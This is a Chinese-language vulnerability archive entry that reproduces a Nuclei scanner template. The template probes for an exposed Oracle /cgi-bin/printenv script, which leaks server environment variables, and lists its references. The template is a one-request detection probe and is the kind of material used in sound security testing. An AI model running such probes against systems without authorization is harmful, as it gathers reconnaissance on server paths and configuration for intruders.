---
title: 'oracle-cgi-printenv: Oracle CGI printenv - Information Disclosure'
cve: ''
severity: 中危
type: ''
vendor: oracle
product: oracle cgi printenv
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/configs/oracle-cgi-printenv.yaml
biupoc_url: https://poc.biu.life/ti/YyjRPPYn8SXzim4sU1hC91QJUhMvO3xC-1ks1D_SSnN-0-UETUB_77_8pP05WMTKVMevcEZKcatn5envzxnj0cPUen1TP4Letqr9IVfucA
references:
- http://www.integrigy.com/security-resources/information-disclosure-through-default-apache-scripts
- https://www.tenable.com/plugins/nessus/10188
- https://blogs.cappriciosec.com/cve/188/cgi-printenv%20-%20%20Exploration%20of%20a%20Legacy%20Script%20and%20its%20Enduring%20Security%20Implications
- https://medium.com/@anshubind89/the-cgi-script-that-should-have-stayed-hidden-how-a-forgotten-diagnostic-file-exposed-an-46e9215743cd
- https://www.kb.cert.org/vuls/id/717827
- https://www.scribd.com/document/750003702/nykaa
- https://enesi.no/2022/11/show-cgi-environment-in-apex/
- https://suite658.rssing.com/chan-7268906/all_p4.html
- https://www.akto.io/test/cgi-script-environment-variable
- https://github.com/apache/httpd/blob/trunk/docs/cgi-examples/printenv
---

# oracle-cgi-printenv: Oracle CGI printenv - Information Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/YyjRPPYn8SXzim4sU1hC91QJUhMvO3xC-1ks1D_SSnN-0-UETUB_77_8pP05WMTKVMevcEZKcatn5envzxnj0cPUen1TP4Letqr9IVfucA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：oracle cgi printenv
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Oracle CGI printenv component is susceptible to an information disclosure vulnerability.

## PoC

```yaml
id: oracle-cgi-printenv

info:
  name: Oracle CGI printenv - Information Disclosure
  author: DhiyaneshDk
  severity: medium
  description: Oracle CGI printenv component is susceptible to an information disclosure vulnerability.
  reference:
    - https://github.com/ilmila/J2EEScan/blob/master/src/main/java/burp/j2ee/issues/impl/OracleCGIPrintEnv.java
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:N/A:N
    cvss-score: 5.3
    cwe-id: CWE-200
  metadata:
    max-request: 1
  tags: exposure,oracle,config,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/cgi-bin/printenv"

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - 'DOCUMENT_ROOT="'

      - type: word
        part: header
        words:
          - "text/plain"

      - type: status
        status:
          - 200
# digest: 4a0a00473045022100b360439d4639fb09ab62423cfff1d9a9abd6303628497c40c9c5db4ed9b95ca602206ebab5f93a1ab0ced7d08d66a40229714b3bad37f1790b4ff59cdce437c98518:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_oracle-cgi-printenv-oracle-cgi-printenv-information-disclosure.yaml`](../../pocs/2025/2025_oracle-cgi-printenv-oracle-cgi-printenv-information-disclosure.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/configs/oracle-cgi-printenv.yaml
- http://www.integrigy.com/security-resources/information-disclosure-through-default-apache-scripts
- https://www.tenable.com/plugins/nessus/10188
- https://blogs.cappriciosec.com/cve/188/cgi-printenv%20-%20%20Exploration%20of%20a%20Legacy%20Script%20and%20its%20Enduring%20Security%20Implications
- https://medium.com/@anshubind89/the-cgi-script-that-should-have-stayed-hidden-how-a-forgotten-diagnostic-file-exposed-an-46e9215743cd
- https://www.kb.cert.org/vuls/id/717827
- https://www.scribd.com/document/750003702/nykaa
- https://enesi.no/2022/11/show-cgi-environment-in-apex/
- https://suite658.rssing.com/chan-7268906/all_p4.html
- https://www.akto.io/test/cgi-script-environment-variable
- https://github.com/apache/httpd/blob/trunk/docs/cgi-examples/printenv
